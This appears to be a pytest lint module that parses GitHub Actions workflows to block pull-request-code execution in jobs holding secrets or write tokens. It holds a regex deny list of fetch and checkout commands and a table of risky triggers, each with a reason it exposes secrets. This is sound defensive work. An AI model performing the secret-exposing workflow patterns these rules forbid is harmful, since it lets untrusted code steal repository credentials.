"""Lints over the workflow files (SDLC.md 7.6 CI-PUBLIC-*). The public workflows live where this checkout keeps them: in `publish/github/workflows/` while that folder
exists (the development repository, which maps it to `.github/workflows/` of the published tree), otherwise in `.github/workflows/` (the published repository, where the
workflows are the public set). Every lint PARSES THE YAML (no text grep over the file), and each has a planted violation that turns it red: a mutation of the real public
file or an inline YAML string.

    L1 (public set)  a job of a workflow triggered by `pull_request` (or the review events, or using `workflow_call`) has `runs-on` exactly the string `ubuntu-latest`.
    L2 (public set)  (a) a job that runs PR code holds no `secrets.` reference and no write permission; (b) in a `pull_request` or `pull_request_target` workflow, a job that
                     holds any secret or any write permission checks out only the base, and runs no `gh pr checkout` or fetch of `refs/pull/`; the one exception is the shared
                     leak-check workflow's job, which may check out only `repository: ${{ job.workflow_repository }}` with `ref: ${{ job.workflow_sha }}` (L2_OWN_CHECKOUT).
                     (e) in a workflow triggered by `pull_request`, `pull_request_review` or `pull_request_review_comment`, NO `secrets` reference anywhere (workflow-level keys and every
                     job, whatever its checkout); `github.token` is allowed. The context name is matched in any case.
                     (d) the overlay secret (OVERLAY_SECRET) is referenced by no job and no workflow-level key except the one named job in L2_SECRET_EXCEPTIONS, which is
                     triggered by `pull_request_target` alone, names an environment, runs on the literal runner, holds read permissions only, checks out the base only (no `ref`,
                     no `repository`), uses no action but actions/checkout, and passes the secret only through a step's `env:` to a staged script. The shared leak-check workflow's job
                     is a second holder shape: its triggers are `workflow_call` alone, `on.workflow_call` declares exactly the input `allowed_terms`, the one output `pr_text_sha256` (its value, the job's output and the script step's id each pinned exactly) and the
                     secret, and its checkout is the one own-repository form (see L2 (c)).
    L3 (public set)  the self-hosted (non-literal) job carries the head.repo condition, and its first step is the API re-check: a `run:` step with no `if:` and no
                     `continue-on-error`, that exits non-zero on a mismatch (the step is also RUN here, against a fake `gh`).
    L4 (public set)  no `${{ }}` in a `run:` string or a github-script `script:` except a short allow-list of contexts that carry no author text.
    L4 (development set)   where the development repository has its own workflows, the older rule: no `${{ github.event.* }}`, `${{ github.head_ref }}` or `${{ inputs.* }}` there.
                     (The allow-list would make the development repository's own files churn; the named rule is kept for them.)

Scope and limits, stated once. These read WORKFLOW FILES only: composite actions and the scripts a step calls (merge_queue.py and the rest) are not read, so an injection
inside a script is outside every lint here. They are structural: the lints do not evaluate a GitHub expression, they look for named parts of it. They judge the files as
they are on the branch under test, so a PR can change a `pull_request` workflow and its own lint's input: these tests pin what the files on the default branch promise.

Rulings: the maintainers' ruling of 2026-11-23 (only collaborators open PRs, issues or comments; any collaborator is trusted; forks cannot open a PR).
"""

import json
import os
import re
import subprocess

import pytest
import yaml

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
SOURCE_DIR = os.path.join(ROOT, "publish", "github", "workflows")
DOT_DIR = os.path.join(ROOT, ".github", "workflows")
DEV_REPO = os.path.isdir(
    SOURCE_DIR
)  # True where the public set is authored (and the development repository's own workflows are .github/workflows)
PUBLIC_DIR = SOURCE_DIR if DEV_REPO else DOT_DIR
DEV_DIR = DOT_DIR if DEV_REPO else None
dev_only = pytest.mark.skipif(
    not DEV_REPO, reason="the development repository's own workflows and scripts exist only there; here the public set is .github/workflows"
)
HEAD_REPO_CLAUSE = "github.event.pull_request.head.repo.full_name == github.repository"
LITERAL = "ubuntu-latest"


def workflow_files(directory):
    return sorted(os.path.join(directory, f) for f in os.listdir(directory) if f.endswith((".yml", ".yaml")))


YAML_MERGE_TAG = "tag:yaml.org,2002:merge"
YAML_BOOL_TAG = "tag:yaml.org,2002:bool"


def yaml_event_features(text):
    """An alias, an anchor or an explicit tag, from the parse events."""
    out = set()
    for ev in yaml.parse(text):
        line = ev.start_mark.line + 1
        if isinstance(ev, yaml.AliasEvent):
            out.add(("an alias", line))
        if getattr(ev, "anchor", None):
            out.add(("an anchor", line))
        if getattr(ev, "tag", None):
            out.add(("an explicit tag", line))
    return out


def yaml_scalar_features(node, is_key):
    if node.tag == YAML_MERGE_TAG:
        return {("a merge key", node.start_mark.line + 1)}
    if not is_key and node.tag == YAML_BOOL_TAG and node.value not in ("true", "false"):
        return {("a boolean spelled for YAML 1.1 only", node.start_mark.line + 1)}
    return set()


def built_key(node):
    """The Python value PyYAML builds for a scalar key node (`on` and `yes` both build True; `1` and `01` both build 1); None when it cannot be built or hashed."""
    try:
        value = yaml.SafeLoader("").construct_object(node, deep=True)
        hash(value)
        return (value,)
    except Exception:
        return None


def yaml_node_features(root):
    """A merge key, a duplicate key in one mapping (`on` and `"on"` are the same key), two keys of one mapping that build the same value once YAML has resolved them (`on` and `yes`,
    `1` and `01`, `null` and `~`: the construction would keep only one of them), a mapping key that is not a scalar, and a YAML 1.1-only boolean value, from the composed nodes."""
    out = set()
    seen = set()

    def walk(node, is_key=False):
        if id(node) in seen:
            return
        seen.add(id(node))
        if isinstance(node, yaml.ScalarNode):
            out.update(yaml_scalar_features(node, is_key))
        elif isinstance(node, yaml.MappingNode):
            keys, built = set(), set()
            for k, v in node.value:
                if not isinstance(k, yaml.ScalarNode):
                    out.add(("a mapping key that is not a scalar", k.start_mark.line + 1))
                elif k.value in keys:
                    out.add(("a duplicate key", k.start_mark.line + 1))
                else:
                    keys.add(k.value)
                    value = built_key(k)
                    if value is not None and value in built:
                        out.add(("two keys that construct to the same value", k.start_mark.line + 1))
                    built.add(value)
                walk(k, True)
                walk(v)
        elif isinstance(node, yaml.SequenceNode):
            for item in node.value:
                walk(item)

    walk(root)
    return out


def yaml_features(text):
    """[(what, line)] for the YAML features this lint cannot judge the way GitHub would, found on the parse events and on the composed NODES (before the loaded workflow is used, so a
    key that the construction would drop is reported from the nodes): a merge key (`<<`), an anchor, an alias, an explicit tag, a duplicate key in one mapping (`on` and `"on"` count as
    the same key), two keys of one mapping that build the same Python value (`on` and `yes`), a mapping key that is not a scalar, and a value written as a YAML 1.1-only boolean (`yes`,
    `no`, `on`, `off`, `True`: only `true` and `false` are accepted). Every level of the document is walked."""
    return sorted(yaml_event_features(text) | yaml_node_features(yaml.compose(text)), key=lambda f: (f[1], f[0]))


class Loaded(dict):
    """A parsed workflow that carries the node-level YAML findings of its own text (`features`), so the lints that take the parsed workflow can report them."""

    features = ()


def load_text(text):
    wf = yaml.safe_load(text)
    assert isinstance(wf, dict) and isinstance(wf.get("jobs"), dict), "not a workflow: no jobs mapping"
    wf = Loaded(wf)
    wf.features = yaml_features(text)
    return wf


def events(wf):
    """The set of trigger names. YAML 1.1 reads the key `on` as the boolean True; `on` may be a string, a list or a mapping."""
    on = wf.get("on", wf.get(True))
    if isinstance(on, str):
        return {on}
    if isinstance(on, list):
        return set(on)
    return set(on or {})


# The triggers a public workflow may use. Everything else is refused outright (trigger_findings), so no rule here has to reason about what an exotic trigger's default
# checkout or payload holds. The comment- and review-driven workflow is the one named exception (L0_EXCEPTIONS below), for its own file only.
ALLOWED_TRIGGERS = ("pull_request", "pull_request_target", "push", "schedule", "workflow_dispatch")
REFUSED_TRIGGERS = {
    "merge_group": "its default checkout is the merge-group commit, which holds PR code, so a ref-less checkout under it runs PR code with whatever the job holds",
    "issue_comment": "runs base code on comment text written by anyone who can comment, with the PR (and so its head) one API call away",
    "pull_request_review": "runs base code on review text and the PR head, with the same reach as issue_comment",
    "pull_request_review_comment": "the same: review-comment text is author text and the PR head is reachable",
    "workflow_run": "runs with the base repository's token and secrets on artifacts and a head sha produced by another workflow's PR run",
    "repository_dispatch": "the payload is chosen by whoever holds a token that may dispatch, not by this repository's files",
    "issues": "runs base code on issue text written by anyone who can open an issue",
    "discussion_comment": "runs base code on comment text, like issue_comment",
    "release": "runs on a ref and a body chosen at release time, outside review",
    "workflow_call": "a reusable workflow runs in its caller's context, with whatever the caller passes: the rules here cannot see the caller",
}


# The named exceptions to the allow-list: a FILE NAME maps to the refused triggers that file alone may use, each with the reason it is safe THERE and the exact `types` it may
# run on. The rule that makes it safe is the same for each: the workflow reads only ids from the event and the text through the API, checks out the default branch (an explicit
# ref) and nothing of a PR, and runs the base code; L2 (d) pins each job's shape. Any other file using one of these triggers stays refused, with its reason from REFUSED_TRIGGERS.
# The shared leak-check workflow is named for `workflow_call` alone (an entry whose `types` is None); every other file using `workflow_call` stays refused with the reason it has in REFUSED_TRIGGERS.
CC = "comment-containment.yml"
SHARED = "shared-leak-check.yml"  # the one reusable workflow (the maintainers' ruling of 2026-11-27 on the name); its source is publish/github/workflows/shared-leak-check.yml
SHARED_HOLDER = (SHARED, "leak-check")  # the shared file's one holder job
# The holder rules (L2 (d)) keep their plants over a `pull_request_target` workflow that holds the token in one staged script step: the shape leak-check.yml had before it became a caller.
# That text is kept as a lint FIXTURE (tests/fixtures/holder-shaped-workflow.yml), judged under the name HOLD, which no real workflow has; the tables carry its entry so the plants run.
HOLD = "holder-fixture.yml"
HOLD_FIXTURE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixtures", "holder-shaped-workflow.yml")
L0_EXCEPTIONS = {
    CC: {
        "issue_comment": {
            "types": ["created", "edited"],
            "reason": "the workflow reads only the comment's id from the event and its text through the API as data, runs the default branch's script, and checks out nothing of a PR",
        },
        "issues": {
            "types": ["opened", "edited"],
            "reason": "the same for an issue's number: its title and body are read through the API as data and never reach a shell",
        },
    },
    SHARED: {
        "workflow_call": {
            "types": None,  # `workflow_call` has no activity types
            "reason": "the shared leak-check workflow is the one reusable workflow of the public set: it declares exactly one input (`allowed_terms`) and one secret, checks out only its own repository "
            "at the sha its caller pinned (`job.workflow_repository`, `job.workflow_sha`; never the caller's code or a PR ref), and reads the pull request through the API as data; "
            "L2 (d) pins its whole shape and L1 its runner, so the rules here judge it by what the file itself declares",
        },
    },
}
# `schedule` is allowed everywhere; for the file named here it is pinned too: exactly this one cron line, and the file's triggers are exactly its exceptions plus `schedule`. The review events
# are NOT in the table: their runs execute on a PR's merge ref, where the workflow file is the PR's own and a default-branch-only environment refuses the run, so they stay refused for
# this file as for every other (a review or review comment is swept on a schedule instead).
L0_SCHEDULE = {CC: [{"cron": "*/10 * * * *"}]}


def trigger_findings(name, wf):
    """Every trigger of the workflow must be in ALLOWED_TRIGGERS, or be one the file `name` is NAMED for in L0_EXCEPTIONS. A refused trigger is reported with its reason where
    REFUSED_TRIGGERS has one; any other trigger is refused as `not in the allow-list`. A file named in L0_EXCEPTIONS must use exactly the triggers of its entry (no other trigger
    beside them) and exactly the `types` each entry gives (a bare trigger, with every activity type, is refused)."""
    named = L0_EXCEPTIONS.get(name, {})
    expected = set(named) | ({"schedule"} if name in L0_SCHEDULE else set())
    out = [
        f"L0 {name}: trigger {e!r} is not allowed ({REFUSED_TRIGGERS.get(e, 'not in the allow-list')})"
        for e in sorted(events(wf))
        if e not in ALLOWED_TRIGGERS and e not in named
    ]
    if named:
        if events(wf) != expected:
            out.append(f"L0 {name}: triggers {sorted(events(wf))} are not exactly the {sorted(expected)} this file is named for")
        on = wf.get("on", wf.get(True))
        if name in L0_SCHEDULE and isinstance(on, dict) and on.get("schedule") != L0_SCHEDULE[name]:
            out.append(f"L0 {name}: trigger 'schedule' is {on.get('schedule')!r} (this file is named for exactly {L0_SCHEDULE[name]!r})")
        for e, entry in named.items():
            types = on.get(e, {}).get("types") if isinstance(on, dict) and isinstance(on.get(e), dict) else None
            if e in events(wf) and types != entry["types"]:
                out.append(f"L0 {name}: trigger {e!r} runs on types {types!r} (this file is named for exactly {entry['types']!r})")
    return out


def checkout_steps(job):
    return [s for s in job.get("steps", []) if str(s.get("uses", "")).startswith("actions/checkout@")]


# ---------------------------------------------------------------------------------------------------------------------------------- L1
def l1_findings(name, wf):
    """L1. In a workflow triggered by `pull_request`, `pull_request_review` or `pull_request_review_comment`, every job's `runs-on` is the literal string `ubuntu-latest`: a `vars.` reference, any other
    expression, a list, a mapping or another label is refused (a repository variable must not be able to move PR code onto a self-hosted runner). A workflow that uses `workflow_call` is
    judged the same way (the shared leak-check workflow's every job runs on the literal, whatever its caller's event); L0 refuses `workflow_call` in any other file, and L1 adds its finding there too."""
    if not events(wf) & (MERGE_REF_EVENTS | {"workflow_call"}):
        return []
    return [
        f"L1 {name}: job {j!r} runs-on {job.get('runs-on')!r} (must be the literal {LITERAL})"
        for j, job in wf["jobs"].items()
        if job.get("runs-on") != LITERAL
    ]


# ---------------------------------------------------------------------------------------------------------------------------------- L2
HEAD_REF = re.compile(
    r"github\s*\.\s*head_ref|github\s*\.\s*event\s*\.\s*pull_request\s*\.\s*head|github\s*\.\s*event\s*\.\s*workflow_run\s*\.\s*head|refs/pull/"
)
SECRET_WORD = re.compile(r"\bsecrets\b", re.I)  # GitHub context names are case-insensitive: `SECRETS.X` is a secrets reference
EXPR_BODY = re.compile(r"\$\{\{(.*?)\}\}", re.S)


def references_secrets(job):
    """True when the job names `secrets` in any expression (`secrets.X`, `secrets['X']`, `toJSON(secrets)`, `secrets` inside a longer expression) or has a `secrets:` key
    (a reusable-workflow call). The word in a step's display name or a comment is not a reference."""

    def keys(n):
        if isinstance(n, dict):
            return list(n) + [k for v in n.values() for k in keys(v)]
        if isinstance(n, list):
            return [k for v in n for k in keys(v)]
        return []

    return any(SECRET_WORD.search(body) for body in EXPR_BODY.findall(yaml.safe_dump(job))) or "secrets" in keys(job)


MERGE_REF_EVENTS = {"pull_request", "pull_request_review", "pull_request_review_comment"}  # the default checkout of these is the PR's merge commit


def runs_pr_code(wf, job):
    """True when the job (a) checks out the head: an actions/checkout whose `ref` (or `repository`) names the PR head (github.head_ref,
    github.event.pull_request.head.*, refs/pull/...); or (b) is in a workflow triggered by `pull_request`, `pull_request_review` or `pull_request_review_comment` and has an
    actions/checkout with NO `ref` (the default of those events is the PR's merge commit), or any checkout when the workflow also has `pull_request`; or (c) runs the queue driver's test
    command (`merge_queue.py test`, any spacing), which fetches the PR head as git objects and runs its checks without any head checkout step.
    LIMITS: a name-based rule for (c), so another script that runs PR code is not seen unless it is added here; a checkout whose `ref` is built by
    another route (a step output) is not seen; a job with no checkout and no (c) step is judged to run no PR code."""
    for s in checkout_steps(job):
        w = s.get("with") or {}
        if HEAD_REF.search(f"{w.get('ref', '')} {w.get('repository', '')}"):
            return True
        if events(wf) & MERGE_REF_EVENTS and not w.get("ref"):
            return True
    return any(re.search(r"merge_queue\.py\s+test\b", str(s.get("run", ""))) for s in job.get("steps", []))


def effective_permissions(wf, job):
    return job["permissions"] if "permissions" in job else wf.get("permissions")


def holds_secret_or_write(wf, job):
    """True when the job references `secrets` in ANY form (`secrets.X`, `secrets['X']`, `toJSON(secrets)`, any expression naming `secrets`), holds a write permission
    (its own `permissions` mapping, or `write`/`write-all`), or declares no `permissions:` at all (it then holds the repository's default token, whose scope may be write)."""
    if references_secrets(job):
        return True
    if "permissions" not in job:
        return True
    perms = job["permissions"]
    if perms in ("write-all", "write"):
        return True
    return isinstance(perms, dict) and any(v == "write" for v in perms.values())


# A job that holds a secret or a write permission may use actions/checkout only with no `ref` (and no `repository`) and may not fetch or check out another ref. A real job that
# needs one of those is named here with its reason; the exception covers `ref: ${{ github.event.repository.default_branch }}` only.
DEFAULT_BRANCH_REF = "${{ github.event.repository.default_branch }}"
L2_EXCEPTIONS = {
    (
        "merge-queue.yml",
        "plan",
    ): "checks out the default branch explicitly: a workflow_dispatch or push from another ref must not run that ref's scripts with these tokens (its `if` also requires the default branch)",
    (
        "merge-queue.yml",
        "queue",
    ): "the same: the write job runs the default branch's scripts only, whatever ref the event came from",
}
# The one job that may check out something other than the base: the shared leak-check workflow's job checks out ITS OWN repository at the sha its caller pinned, in exactly this form
# (both keys, the literal strings, no other value: never the caller's code, never a PR ref). Every other job that holds a secret, a write permission or the default token stays under the
# old rule above. L2 (d) applies the same form to the job's holder entry (holder_step_findings).
OWN_CHECKOUT = {"repository": "${{ job.workflow_repository }}", "ref": "${{ job.workflow_sha }}"}
L2_OWN_CHECKOUT = {
    SHARED_HOLDER: "the shared workflow runs in its callers' repositories, so its own scripts are obtained by checking out the repository that holds the workflow file at the commit of that file "
    "(`job.workflow_repository`, `job.workflow_sha`), never the caller's repository, never a PR ref and never a default checkout",
}
# The secrets of the public set that only a named job may reference (L2 (d)). A secret's holders are listed with the reason in L2_SECRET_EXCEPTIONS, and each holder's whole shape
# (its workflow's triggers, its environment, the one script and subcommand it runs) is in HOLDER_SHAPE. The names are constants here, in the workflow headers and in the scripts;
# renaming one is a change to all of them.
#   OVERLAY_READ_TOKEN      a read-only token for the private overlay repository, which holds the rules the leak checks apply (two holders: the pull-request check and the comment scan)
#   COMMENT_MINIMISE_TOKEN  a write token that hides a comment (one holder: the minimise job)
#   OVERLAY_ALERT_TOKEN     a token that opens an issue in the overlay repository (one holder: the alert job)
OVERLAY_SECRET = "OVERLAY_READ_TOKEN"
MINIMISE_SECRET = "COMMENT_MINIMISE_TOKEN"
ALERT_SECRET = "OVERLAY_ALERT_TOKEN"
SECRETS = (OVERLAY_SECRET, MINIMISE_SECRET, ALERT_SECRET)
L2_SECRET_EXCEPTIONS = {
    (
        HOLD,
        "leak-check",
    ): "a fixture holder (the shape leak-check.yml had before it became a caller): reads the private rules from the overlay repository through the API with the read-only overlay token, and reads the pull request through the API as data: "
    "it checks out the base repository only (no `ref`, no `repository`), runs the base branch's script, and never checks out, builds or runs anything from the pull request",
    (
        CC,
        "detect",
    ): "reads the same private rules with this workflow's own copy of the read-only token, and reads the comment or issue the event names, or the sweep's lists of reviews and review comments, through the API as data (ids only come from the event): "
    "it checks out the default branch only (no ref, no repository), runs that branch's script, and writes nothing to GitHub",
    (
        CC,
        "minimise",
    ): "holds the write token that hides a comment and nothing else: it runs one subcommand of the base script on an id and a kind that the detect job handed on, each checked against a fixed shape by the script",
    (
        CC,
        "alert",
    ): "holds the token that opens an issue in the overlay repository and nothing else: it runs one subcommand of the base script on rule names, a count and an address that the detect job handed on, each checked against a fixed shape by the script",
    SHARED_HOLDER: "the shared leak-check workflow, called by each consumer's thin calling job with that consumer's read-only overlay token passed by name: it reads the private rules from the overlay repository "
    "and the pull request (title, body, commit messages, file blobs) through the API as data, checks out only its own repository at the sha its caller pinned (`job.workflow_repository`, "
    "`job.workflow_sha`; never the caller's code or a PR ref), declares exactly one input (`allowed_terms`) and exactly the one secret, and runs one staged script",
}
PR_TARGET = frozenset({"pull_request_target"})


def shape_keys(workflow, job, script, env, checkout=("uses", "with"), with_=("persist-credentials",)):
    """The keys one holder may have at each level (every other key is a finding that names it): the workflow, the job, the checkout step and its `with:`, the script step and its `env:`."""
    return {
        "workflow": frozenset(workflow),
        "job": frozenset(job),
        "checkout": frozenset(checkout),
        "with": frozenset(with_),
        "script": frozenset(script),
        "env": frozenset(env),
    }


_JOB = ("environment", "name", "permissions", "runs-on", "steps", "timeout-minutes")
_JOB_GATED = _JOB + ("if", "needs")  # the comment workflow's minimise and alert jobs are gated by `if:` and `needs:` today
_CC_WORKFLOW = ("name", "on", "permissions", "jobs")
HOLDER_SHAPE = {
    (HOLD, "leak-check"): {
        "secret": OVERLAY_SECRET,
        "triggers": PR_TARGET,
        "environment": "leak-check",
        "script": "leak_check.py",
        "subcommand": None,
        "ref": None,
        "keys": shape_keys(
            ("name", "on", "permissions", "concurrency", "jobs"), _JOB, ("env", "name", "run"), ("GITHUB_TOKEN", "LC_OVERLAY_REPO", OVERLAY_SECRET)
        ),
    },
    (CC, "detect"): {
        "secret": OVERLAY_SECRET,
        "triggers": frozenset(L0_EXCEPTIONS[CC]) | {"schedule"},
        "environment": "comment-containment",
        "script": "comment_containment.py",
        "subcommand": "detect",
        "ref": None,
        "keys": shape_keys(_CC_WORKFLOW, _JOB + ("outputs",), ("env", "id", "name", "run"), ("GITHUB_TOKEN", "LC_OVERLAY_REPO", OVERLAY_SECRET)),
    },
    (CC, "minimise"): {
        "secret": MINIMISE_SECRET,
        "triggers": frozenset(L0_EXCEPTIONS[CC]) | {"schedule"},
        "environment": "comment-minimise",
        "script": "comment_containment.py",
        "subcommand": "minimise",
        "ref": None,
        "keys": shape_keys(_CC_WORKFLOW, _JOB_GATED, ("env", "name", "run"), ("CC_HITS", MINIMISE_SECRET)),
    },
    (CC, "alert"): {
        "secret": ALERT_SECRET,
        "triggers": frozenset(L0_EXCEPTIONS[CC]) | {"schedule"},
        "environment": "comment-alert",
        "script": "comment_containment.py",
        "subcommand": "alert",
        "ref": None,
        "keys": shape_keys(
            _CC_WORKFLOW,
            _JOB_GATED,
            ("env", "name", "run"),
            ("CC_DETECT_RESULT", "CC_GAP", "CC_HITS", "CC_MINIMISE_RESULT", "CC_OVERFLOW", "CC_REFUSED", "LC_OVERLAY_REPO", ALERT_SECRET),
        ),
    },
    # The shared workflow's holder: called by other repositories' workflows, so its trigger is `workflow_call` alone; it declares exactly the inputs and secrets named here (checked by
    # shared_shape_findings); its checkout is the one form of OWN_CHECKOUT (L2_OWN_CHECKOUT), so `ref` stays None for the rest of the rule; the declared input may reach only its script's `env:`.
    SHARED_HOLDER: {
        "secret": OVERLAY_SECRET,
        "triggers": frozenset({"workflow_call"}),
        "environment": "leak-check",
        "script": "leak_check.py",
        "subcommand": None,
        "ref": None,
        "inputs": ("allowed_terms",),
        "declared_secrets": (OVERLAY_SECRET,),
        # `strict` adds what only a reusable file needs: exactly one job; the node-level YAML findings; the one declared input pinned exactly (optional, a string, default the empty
        # JSON list, so that with none passed nothing is suppressed); the secret declaration exact; the one place an `inputs.` expression may be (the value of the script step's env
        # key ALLOWED_TERMS, exactly `${{ inputs.allowed_terms }}`); and no `${{ }}` outside the checkout's two keys and the script step's env values.
        "strict": True,
        "input_pin": {"allowed_terms": {"type": "string", "required": False, "default": "[]"}},
        "input_env": {"ALLOWED_TERMS": "allowed_terms"},
        # The one output: the `workflow_call` output, the job output and the id of the script step that writes it, each pinned to the exact value below (an
        # expression of exactly that form and nothing else; a `description` that is a string is the only other key of the `workflow_call` output). The script's own tests pin what it writes.
        "call_outputs": {"pr_text_sha256": "${{ jobs.leak-check.outputs.pr_text_sha256 }}"},
        "job_outputs": {"pr_text_sha256": "${{ steps.scan.outputs.pr_text_sha256 }}"},
        "output_step_id": "scan",
        "job_output_expressions": frozenset({"steps.scan.outputs.pr_text_sha256"}),
        "workflow_call_keys": frozenset({"inputs", "outputs", "secrets"}),
        "keys": shape_keys(
            ("name", "on", "permissions", "jobs"),
            _JOB + ("outputs",),
            ("env", "id", "name", "run"),
            ("GITHUB_TOKEN", "LC_OVERLAY_REPO", OVERLAY_SECRET, "ALLOWED_TERMS"),
            with_=("persist-credentials", "repository", "ref"),
        ),
    },
}
FORBIDDEN_RUN = re.compile(
    r"\bgit\s+(fetch|checkout|pull|switch|clone)\b|\bgh\s+(pr\s+checkout|co)\b|refs/pull/|\bpull/[0-9$]+[A-Za-z_]*/head\b"
)


def pr_workflow_secret_findings(name, wf):
    """L2 (e): see l2_findings."""
    out = []
    if events(wf) & MERGE_REF_EVENTS:
        # L2 (e): the workflow runs on the PR's merge ref, so its file is the PR's own and no job of it may reference a secret, PR-code job or not. A workflow-level key reaches
        # every job. The PR-code jobs are reported by (a) below, so each is named once. `secrets.GITHUB_TOKEN` is a `secrets` reference here as in (a): it is refused too.
        for k, v in wf.items():
            if k != "jobs" and references_secrets({k: v}):
                out.append(f"L2 {name}: workflow-level key {k!r} references secrets in a workflow that runs on a pull request (no secret may be named anywhere in it)")
        for j, job in wf["jobs"].items():
            if not runs_pr_code(wf, job) and references_secrets(job):
                out.append(f"L2 {name}: job {j!r} references secrets in a workflow that runs on a pull request (no secret may be named anywhere in it)")
    return out


def secret_job_checkout_findings(name, j, job):
    """L2 (c)'s checkout rule for a job that holds a secret, a write permission or the default token: no `ref` and no `repository` (the default branch by explicit `ref` for a job named in
    L2_EXCEPTIONS); a job named in L2_OWN_CHECKOUT must name exactly OWN_CHECKOUT's two literal strings instead."""
    out = []
    for s in checkout_steps(job):
        w = s.get("with") or {}
        if (name, j) in L2_OWN_CHECKOUT:
            if (w.get("repository"), w.get("ref")) != (OWN_CHECKOUT["repository"], OWN_CHECKOUT["ref"]):
                out.append(
                    f"L2 {name}: job {j!r} holds a secret, a write permission or the default token and checks out `repository: {w.get('repository')}` with `ref: {w.get('ref')}` "
                    f"(this job may check out only `repository: {OWN_CHECKOUT['repository']}` with `ref: {OWN_CHECKOUT['ref']}`)"
                )
            continue
        ref = w.get("ref")
        if ref is not None and not ((name, j) in L2_EXCEPTIONS and ref == DEFAULT_BRANCH_REF):
            out.append(f"L2 {name}: job {j!r} holds a secret, a write permission or the default token and checks out `ref: {ref}` (no `ref` is allowed)")
        if w.get("repository") is not None:
            out.append(f"L2 {name}: job {j!r} holds a secret, a write permission or the default token and checks out another `repository`")
    return out


def l2_findings(name, wf):
    """L2 (a). A job that runs PR code (runs_pr_code) must hold: no `secrets` reference anywhere in the job (its own `env`, `with`, `run`, `if`...), and
    `permissions` stated on the job as a non-empty mapping with `contents: read` and no value other than `read` or `none`. A missing job-level
    `permissions` is refused too (it would inherit the repository default, which may be write).
    L2 (b). EVERY job of EVERY workflow, whatever its trigger, declares `permissions:` on the job itself (none may rely on the repository's default token).
    L2 (c). A job that holds a secret, a write permission or the default token (holds_secret_or_write) uses actions/checkout only with no `ref` and no `repository`, and its
    run text never runs `git fetch`, `git checkout`, `git pull`, `git switch`, `git clone`, `gh pr checkout` or `gh co`, nor names `refs/pull/` or `pull/<n>/head`. A job named
    in L2_EXCEPTIONS may check out `ref: ${{ github.event.repository.default_branch }}` (the reason is in the table). A job named in L2_OWN_CHECKOUT (the shared leak-check workflow's one
    job) is not under that sentence: every checkout of it must name BOTH `repository: ${{ job.workflow_repository }}` and `ref: ${{ job.workflow_sha }}`, those literal strings and no other value.
    L2 (e). In a workflow triggered by `pull_request`, `pull_request_review` or `pull_request_review_comment`, NO `secrets` reference anywhere: not at workflow level (`env`, ...), not
    in any job, whether or not the job runs PR code. Other triggers keep the named-holder rules of l2_secret_findings.
    LIMITS: `secrets: inherit` and a job's `uses:` of a reusable workflow are not followed; `github.token` is not a `secrets` reference and is allowed (it is bounded by the job's permissions);
    run text is matched by spelling, so a fetch hidden in a script the step calls is not seen (those scripts are not read)."""
    out = pr_workflow_secret_findings(name, wf)
    for j, job in wf["jobs"].items():
        if runs_pr_code(wf, job):
            if references_secrets(job):
                out.append(f"L2 {name}: job {j!r} runs PR code and references secrets.")
            perms = job.get("permissions")
            if not isinstance(perms, dict) or not perms:
                out.append(
                    f"L2 {name}: job {j!r} runs PR code and states no job-level permissions mapping (effective: {effective_permissions(wf, job)!r})"
                )
            else:
                if perms.get("contents") != "read":
                    out.append(f"L2 {name}: job {j!r} runs PR code and does not hold `contents: read`")
                for k, v in perms.items():
                    if v not in ("read", "none"):
                        out.append(f"L2 {name}: job {j!r} runs PR code and holds `{k}: {v}` (only read or none)")
        elif "permissions" not in job:
            out.append(f"L2 {name}: job {j!r} declares no `permissions:` (it would hold the repository's default token)")
        if not holds_secret_or_write(wf, job):
            continue
        out += secret_job_checkout_findings(name, j, job)
        for s in job.get("steps", []):
            text = f"{s.get('run', '')} {yaml.safe_dump(s.get('with') or {})}"
            m = FORBIDDEN_RUN.search(text)
            if m:
                out.append(f"L2 {name}: job {j!r} holds a secret, a write permission or the default token and runs `{m.group().strip()}`")
    return out


STAGED_SCRIPT_RUN = re.compile(r"python3 \.github/workflows/scripts/[A-Za-z0-9_]+\.py( [a-z]+)?( --[a-z-]+[ =][0-9.]+)*")
DYNAMIC_SECRETS = re.compile(r"\bsecrets\b(?!\s*\.\s*[A-Za-z_])", re.I)
# The only expressions a holder job's `env:` values and `outputs:` may hold: the job's read-only token, a secret (checked separately to be its own), an earlier job's output or
# result, and its own step's output. Nothing the event carries (a comment's text, a title) can reach a holder's environment by this route.
HOLDER_EXPRESSION = re.compile(
    r"github\.token|secrets\.[A-Z_]+|needs\.[a-z-]+\.outputs\.[a-z]+|needs\.[a-z-]+\.result|steps\.[a-z]+\.outputs\.[a-z]+"
)
INPUTS_WORD = re.compile(r"\binputs\b", re.I)  # the `inputs` context in any spelling: `inputs.x`, `INPUTS.x`, `inputs['x']`, `toJSON(inputs)`, `github.event.inputs.x`
INPUT_EXPRESSION = "${{ inputs.allowed_terms }}"
NEEDS_REF = re.compile(r"needs\.([a-z-]+)\.(outputs\.[a-z]+|result)")
STEPS_REF = re.compile(r"steps\.([a-z]+)\.outputs\.[a-z]+")


def mentions_secret(node, secret):
    return re.search(re.escape(secret), yaml.safe_dump(node), re.I) is not None


def mentions_overlay_secret(node):
    return mentions_secret(node, OVERLAY_SECRET)


def mentions_any_secret(node):
    return any(mentions_secret(node, s) for s in SECRETS)


def holder_run(spec):
    """The whole `run:` a holder's secret step may have: its one staged script, its subcommand if it has one, and numeric options."""
    sub = f" {spec['subcommand']}" if spec["subcommand"] else ""
    return re.compile(r"python3 \.github/workflows/scripts/" + re.escape(spec["script"]) + sub + r"( --[a-z-]+[ =][0-9.]+)*")


def holder_step_findings(name, wf, j, k, s, spec):
    """The steps of a named holder: only actions/checkout runs beside the secret, the checkout is the base's own (the default branch by explicit ref where the holder's events
    default to a PR merge commit), the secret is named only in the `env:` of a step that runs one staged script, no other secret is named there, and the `env:` holds no
    expression that could carry event text."""
    out = []
    uses = str(s.get("uses", ""))
    if uses and not uses.startswith("actions/checkout@"):
        out.append(f"L2 {name}: holder {j!r} step {k + 1} uses {uses.split('@')[0]!r} (only actions/checkout may run beside the secret)")
    if uses.startswith("actions/checkout@"):
        w = s.get("with") or {}
        if (name, j) in L2_OWN_CHECKOUT:
            if (w.get("repository"), w.get("ref")) != (OWN_CHECKOUT["repository"], OWN_CHECKOUT["ref"]):
                out.append(
                    f"L2 {name}: holder {j!r} checks out `repository: {w.get('repository')}` with `ref: {w.get('ref')}` "
